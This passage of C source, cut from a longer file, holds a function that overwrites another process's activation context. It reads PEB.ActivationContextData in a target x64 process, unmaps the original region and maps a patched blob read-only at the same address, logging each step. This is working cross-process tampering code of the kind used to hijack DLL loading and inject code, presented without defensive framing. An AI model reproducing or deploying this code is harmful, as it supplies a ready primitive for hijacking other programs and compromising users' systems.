        !pNtUnmapViewOfSection || !pNtQueryInformationProcess ||
        !hProcess || !actCtxBlob || actCtxSize < sizeof(ACTIVATION_CONTEXT_DATA) ||
        actCtxSize > ACTCTX_MAX_BLOB_SIZE || !commitStarted)
        return STATUS_INVALID_PARAMETER;

    *commitStarted = FALSE;

    PROCESS_BASIC_INFORMATION pbi = { 0 };
    ULONG returnLength = 0;
    NTSTATUS status = pNtQueryInformationProcess(
        hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &returnLength);
    if (!NT_SUCCESS(status) || !pbi.PebBaseAddress) {
        printf("[ERROR] NtQueryInformationProcess failed: 0x%08lX\n", (unsigned long)status);
        return status;
    }

    ULONG_PTR wow64Peb = 0;
    status = pNtQueryInformationProcess(
        hProcess, ProcessWow64Information, &wow64Peb, sizeof(wow64Peb), &returnLength);
    if (!NT_SUCCESS(status) || wow64Peb != 0) {
        printf("[ERROR] Target is not a native x64 process (WOW64 PEB=%p, status=0x%08lX).\n",
               (void*)wow64Peb, (unsigned long)status);
        return NT_SUCCESS(status) ? STATUS_NOT_SUPPORTED : status;
    }

    PVOID originalAddress = NULL;
    SIZE_T bytesRead = 0;
    status = pNtReadVirtualMemory(
        hProcess,
        (PVOID)((ULONG_PTR)pbi.PebBaseAddress + PEB_ACTIVATION_CONTEXT_DATA_OFFSET_X64),
        &originalAddress, sizeof(originalAddress), &bytesRead);
    if (!NT_SUCCESS(status) || bytesRead != sizeof(originalAddress) || !originalAddress) {
        printf("[ERROR] Reading PEB.ActivationContextData failed: 0x%08lX\n",
               (unsigned long)status);
        return NT_SUCCESS(status) ? STATUS_INVALID_PARAMETER : status;
    }
    printf("[INFO] Original PEB.ActivationContextData = %p\n", originalAddress);

    LARGE_INTEGER sectionSize;
    sectionSize.QuadPart = (LONGLONG)actCtxSize;
    HANDLE section = NULL;
    status = pNtCreateSection(
        &section, SECTION_ALL_ACCESS, NULL, &sectionSize,
        PAGE_READWRITE, SEC_COMMIT, NULL);
    if (!NT_SUCCESS(status)) {
        printf("[ERROR] NtCreateSection failed: 0x%08lX\n", (unsigned long)status);
        return status;
    }

    PVOID localView = NULL;
    SIZE_T localViewSize = 0;
    status = pNtMapViewOfSection(
        section, NtCurrentProcess(), &localView, 0, 0, NULL,
        &localViewSize, ViewUnmap, 0, PAGE_READWRITE);
    if (!NT_SUCCESS(status)) {
        printf("[ERROR] Local NtMapViewOfSection failed: 0x%08lX\n", (unsigned long)status);
        CloseHandle(section);
        return status;
    }
    if (localViewSize != 0 && localViewSize < actCtxSize) {
        printf("[ERROR] Local section view is smaller than the AC blob.\n");
        pNtUnmapViewOfSection(NtCurrentProcess(), localView);
        CloseHandle(section);
        return STATUS_BUFFER_TOO_SMALL;
    }

    memcpy(localView, actCtxBlob, actCtxSize);
    status = pNtUnmapViewOfSection(NtCurrentProcess(), localView);
    if (!NT_SUCCESS(status)) {
        printf("[ERROR] Unmapping the local section view failed: 0x%08lX\n",
               (unsigned long)status);
        CloseHandle(section);
        return status;
    }
    printf("[SUCCESS] Patched AC blob staged in a page-file section (%zu bytes).\n", actCtxSize);

    status = pNtUnmapViewOfSection(hProcess, originalAddress);
    if (!NT_SUCCESS(status)) {
        printf("[ERROR] Unmapping the original AC failed: 0x%08lX\n", (unsigned long)status);
        CloseHandle(section);
        return status;
    }

    *commitStarted = TRUE;
    printf("[INFO] Original AC region unmapped at %p; replacement is now mandatory.\n",
           originalAddress);

    PVOID remoteBase = originalAddress;
    SIZE_T remoteViewSize = actCtxSize;
    status = pNtMapViewOfSection(
        section, hProcess, &remoteBase, 0, 0, NULL,
        &remoteViewSize, ViewUnmap, 0, PAGE_READONLY);
    if (!NT_SUCCESS(status)) {
        printf("[ERROR] Remote NtMapViewOfSection failed: 0x%08lX\n", (unsigned long)status);
        CloseHandle(section);
        return status;
    }

    if (remoteBase != originalAddress) {
        printf("[ERROR] Replacement mapped at %p instead of required address %p.\n",
               remoteBase, originalAddress);
        pNtUnmapViewOfSection(hProcess, remoteBase);
        CloseHandle(section);
        return STATUS_CONFLICTING_ADDRESSES;
    }

    ACTIVATION_CONTEXT_DATA remoteHeader = { 0 };
    SIZE_T verified = 0;
    status = pNtReadVirtualMemory(
        hProcess, remoteBase, &remoteHeader, sizeof(remoteHeader), &verified);
    if (!NT_SUCCESS(status) || verified != sizeof(remoteHeader) ||
        remoteHeader.Magic != ACTX_MAGIC || remoteHeader.TotalSize != actCtxSize) {
        printf("[ERROR] Replacement AC verification failed: status=0x%08lX read=%zu/%zu\n",
               (unsigned long)status, verified, sizeof(remoteHeader));
        CloseHandle(section);
        return NT_SUCCESS(status) ? STATUS_INVALID_IMAGE_FORMAT : status;
    }

    printf("[SUCCESS] Read-only replacement AC mapped and verified at %p.\n", remoteBase);
    CloseHandle(section);
    return STATUS_SUCCESS;
}
